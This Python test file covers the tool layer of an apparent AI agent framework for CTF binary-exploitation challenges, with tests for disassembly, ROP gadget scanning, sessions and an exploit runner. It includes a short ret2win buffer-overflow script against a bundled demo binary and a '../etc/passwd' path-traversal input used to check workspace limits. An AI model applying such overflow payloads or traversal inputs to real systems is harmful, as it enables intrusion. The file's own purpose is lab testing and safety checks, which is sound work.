"""工具层测试：pwn_info / disasm / gadgets / files / py / session / exploit / output。"""
from __future__ import annotations

import os
import shutil
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from zc.tools import build, wsl
from zc.tools.output import clean_env, hexdump, is_binary, render
from zc.tools.gadgets import scan_gadgets

DEMO = ROOT / "challenges" / "demo-ret2win"


class ToolsTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.td = tempfile.TemporaryDirectory()
        cls.ws = Path(cls.td.name) / "ws"
        cls.ws.mkdir()
        shutil.copy(DEMO / "vuln", cls.ws / "vuln")
        shutil.copy(DEMO / "README.md", cls.ws / "README.md")
        cls.specs, cls.dispatch = build(
            cls.ws, cls.ws / ".art",
            tools=["files", "py", "pwn_info", "disasm", "gadgets", "session", "exploit"],
            session_env={"ZC_FLAG": "flag{unit_test_flag}"},
        )
        cls.dispatch = staticmethod(cls.dispatch)

    @classmethod
    def tearDownClass(cls):
        cleanup = getattr(cls.dispatch, "cleanup", None)
        if cleanup:
            cleanup()
        cls.td.cleanup()

    def test_specs_include_pwn_tools(self):
        names = {s["function"]["name"] for s in self.specs}
        for want in ("exec", "read_file", "write_file", "list_dir", "py", "pwn_info",
                     "disasm", "gadgets", "exploit"):
            self.assertIn(want, names)
        if (not wsl.is_windows()) or wsl.wsl_available():
            self.assertIn("session", names)

    def test_pwn_info(self):
        out = self.dispatch("pwn_info", {"path": "vuln"})
        self.assertIn('"prot.pie"', out)
        self.assertIn("false", out)
        self.assertIn('"prot.canary"', out)
        self.assertIn("win", out)

    def test_disasm(self):
        out = self.dispatch("disasm", {"path": "vuln", "start": "0x1252", "size": "0x20"})
        self.assertIn("lea rax, [rbp - 0x40]", out)
        self.assertIn("mov edx, 0xc8", out)

    def test_disasm_accepts_va_and_symbol(self):
        # non-PIE 虚拟地址应自动换算成文件偏移（0x401252 → 0x1252）
        out = self.dispatch("disasm", {"path": "vuln", "start": "0x401252", "size": "0x20"})
        self.assertIn("lea rax, [rbp - 0x40]", out)
        self.assertIn("按虚拟地址解析", out)
        out2 = self.dispatch("disasm", {"path": "vuln", "symbol": "win", "size": "0x10"})
        self.assertIn("symbol win", out2)
        self.assertIn("0x4011b6", out2)

    def test_exec_wsl_flag_ignored_on_posix(self):
        if os.name == "nt":
            self.skipTest("POSIX only")
        out = self.dispatch("exec", {"command": "echo hello_wsl", "wsl": True})
        self.assertIn("exit=0", out)
        self.assertIn("hello_wsl", out)

    def test_pwn_info_libc_compact(self):
        candidates = (
            "/lib/x86_64-linux-gnu/libc.so.6",
            "/usr/lib/x86_64-linux-gnu/libc.so.6",
            "/lib64/libc.so.6",
        )
        src = next((c for c in candidates if Path(c).is_file()), None)
        if not src:
            self.skipTest("no system libc")
        shutil.copy(src, self.ws / "libc.so.6")
        out = self.dispatch("pwn_info", {"path": "libc.so.6"})
        self.assertIn('"kind": "libc"', out)
        self.assertIn('"system"', out)
        self.assertIn('"__free_hook"', out)
        self.assertLess(len(out), 6000)      # 精简块，不再输出十几 KB 无关事实

    def test_registry_concurrency_metadata(self):
        # Claude isConcurrencySafe / Pi executionMode 的同类元数据：只读工具才并行
        par = self.dispatch.registry.parallel_tools()
        for name in ("read_file", "list_dir", "pwn_info", "disasm", "gadgets"):
            self.assertIn(name, par)
        for name in ("exec", "write_file", "exploit", "session", "py"):
            self.assertNotIn(name, par)

    def test_gadgets_scanner_unit(self):
        # 构造一段已知字节：pop rdi; ret / pop rsi; pop r15; ret / syscall; ret / leave; ret
        data = b"\x5f\xc3" + b"\x5e\x41\x5f\xc3" + b"\x0f\x05\xc3" + b"\xc9\xc3"
        gs = dict(scan_gadgets(data, 0x1000, 0, 64, 8))
        self.assertEqual(gs.get(0x1000), "pop rdi ; ret")
        self.assertEqual(gs.get(0x1002), "pop rsi ; pop r15 ; ret")
        self.assertEqual(gs.get(0x1006), "syscall ; ret")
        self.assertEqual(gs.get(0x1009), "leave ; ret")

    def test_gadgets_tool_on_demo(self):
        out = self.dispatch("gadgets", {"path": "vuln"})
        self.assertIn("leave ; ret", out)
        out2 = self.dispatch("gadgets", {"path": "vuln", "filter": "leave"})
        self.assertIn("leave ; ret", out2)

    def test_files(self):
        out = self.dispatch("write_file", {"path": "a/b.txt", "content": "hello\n"})
        self.assertIn("exit=0", out)
        out = self.dispatch("read_file", {"path": "a/b.txt"})
        self.assertIn("hello", out)
        out = self.dispatch("list_dir", {"path": "."})
        self.assertIn("vuln", out)
        # 拒绝 .env
        out = self.dispatch("read_file", {"path": ".env"})
        self.assertIn("exit=1", out)

    def test_py_persistent_state(self):
        out = self.dispatch("py", {"code": "zz_var = 40\nprint(zz_var + 2)"})
        self.assertIn("42", out)
        out = self.dispatch("py", {"code": "print(zz_var + 1)"})
        self.assertIn("41", out)

    def test_session_echo(self):
        if wsl.is_windows() and not wsl.wsl_available():
            self.skipTest("no WSL")
        out = self.dispatch("session", {"action": "start", "argv": ["cat"]})
        self.assertIn("已启动", out)
        out = self.dispatch("session", {"action": "send", "sid": "s1", "text": "hello",
                                         "newline": True})
        self.assertIn("已发送", out)
        out = self.dispatch("session", {"action": "recv", "sid": "s1", "timeout": 1,
                                         "wait": "hello"})
        self.assertIn("hello", out)
        out = self.dispatch("session", {"action": "close", "sid": "s1"})
        self.assertIn("已结束", out)

    def test_exploit_demo_ret2win(self):
        if wsl.is_windows() and not wsl.wsl_available():
            self.skipTest("no WSL")
        exp = self.ws / "exp.py"
        exp.write_text(
            "import os\n"
            "from zc_pwn import *\n"
            "elf = ELF('./vuln')\n"
            "p = process('./vuln')\n"
            "p.recvuntil(b'Input: ')\n"
            "p.send(flat(b'A' * 0x48, elf.symbols['win']))\n"
            "print(p.recvall(timeout=2).decode('utf-8', 'replace'))\n",
            encoding="utf-8",
        )
        out = self.dispatch("exploit", {"path": "exp.py"})
        self.assertIn("Congratulations", out)
        self.assertIn("flag{unit_test_flag}", out)


class PwnkitBridgeTests(unittest.TestCase):
    r"""pwnkit 桥（真实调用本机 D:\pwnkit；没装就跳过）。"""

    @classmethod
    def setUpClass(cls):
        from zc.tools import pwnkit_bridge
        if pwnkit_bridge.find_home() is None:
            raise unittest.SkipTest("pwnkit not installed")
        cls.td = tempfile.TemporaryDirectory()
        cls.ws = Path(cls.td.name) / "ws"
        cls.ws.mkdir()
        shutil.copy(DEMO / "vuln", cls.ws / "vuln")
        cls.specs, cls.dispatch = build(cls.ws, cls.ws / ".art", tools=["files", "pwnkit"])
        cls.dispatch = staticmethod(cls.dispatch)

    @classmethod
    def tearDownClass(cls):
        cleanup = getattr(cls.dispatch, "cleanup", None)
        if cleanup:
            cleanup()
        cls.td.cleanup()

    def test_tool_registered_and_brief(self):
        names = {s["function"]["name"] for s in self.specs}
        self.assertIn("pwnkit", names)
        out = self.dispatch("pwnkit", {"action": "brief", "binary": "vuln"})
        self.assertIn("exit=0", out)
        self.assertIn("已实测", out)
        self.assertIn("prot.pie", out)

    def test_run_allowlisted_action(self):
        out = self.dispatch("pwnkit", {"action": "run", "module": "pwntools",
                                       "op": "checksec", "binary": "vuln"})
        if "exit=0" not in out and ("WSL" in out or "wsl" in out):
            self.skipTest("WSL / pwnkit execution layer unavailable")
        self.assertIn("exit=0", out)
        self.assertIn("NX", out)

    def test_dangerous_action_blocked(self):
        out = self.dispatch("pwnkit", {"action": "run", "module": "pwntools",
                                       "op": "exec", "params": {"code": "print(1)"}})
        self.assertIn("exit=1", out)
        self.assertIn("不支持动作", out)
        self.assertIn("exploit", out)

    def test_workspace_boundary(self):
        out = self.dispatch("pwnkit", {"action": "brief", "binary": "../etc/passwd"})
        self.assertIn("exit=1", out)
        self.assertIn("越界", out)


class OutputTests(unittest.TestCase):
    def test_binary_detect_and_hexdump(self):
        self.assertTrue(is_binary(b"\x7fELF\x00\x01"))
        self.assertFalse(is_binary("中文文本".encode("utf-8")))
        hd = hexdump(b"ABC\x00")
        self.assertIn("41 42 43 00", hd)

    def test_render_ok(self):
        s = render(tool="t", call="c", data=b"hello", exit_code=0)
        self.assertIn("exit=0", s)
        self.assertIn("hello", s)

    def test_render_strips_ansi(self):
        s = render(tool="t", call="c", data=b"\x1b[31mred\x1b[0m ok", exit_code=0)
        self.assertIn("red ok", s)
        self.assertNotIn("\x1b", s)

    def test_render_line_limit(self):
        from zc.tools.output import MAX_LINES
        data = "\n".join(f"L{i:05d}" for i in range(MAX_LINES + 500)).encode()
        s = render(tool="t", call="c", data=data, exit_code=0)
        self.assertIn(f"超过 {MAX_LINES} 行上限", s)
        # 仍然保留头尾
        self.assertIn("L00000", s)
        self.assertIn(f"L{MAX_LINES + 499:05d}", s)
        self.assertLess(s.count("\n"), MAX_LINES + 20)

    def test_clean_env_strips_secrets(self):
        env = {
            "PATH": "/bin", "DEEPSEEK_API_KEY": "sk-secret", "ZC_MODEL": "x",
            "MY_TOKEN_PATH": "/x", "USERPROFILE": "C:/u", "RANDOM_VAR": "1",
        }
        c = clean_env(env)
        self.assertIn("PATH", c)
        self.assertIn("USERPROFILE", c)
        self.assertNotIn("DEEPSEEK_API_KEY", c)
        self.assertNotIn("ZC_MODEL", c)
        self.assertNotIn("MY_TOKEN_PATH", c)
        self.assertNotIn("RANDOM_VAR", c)


if __name__ == "__main__":
    unittest.main()
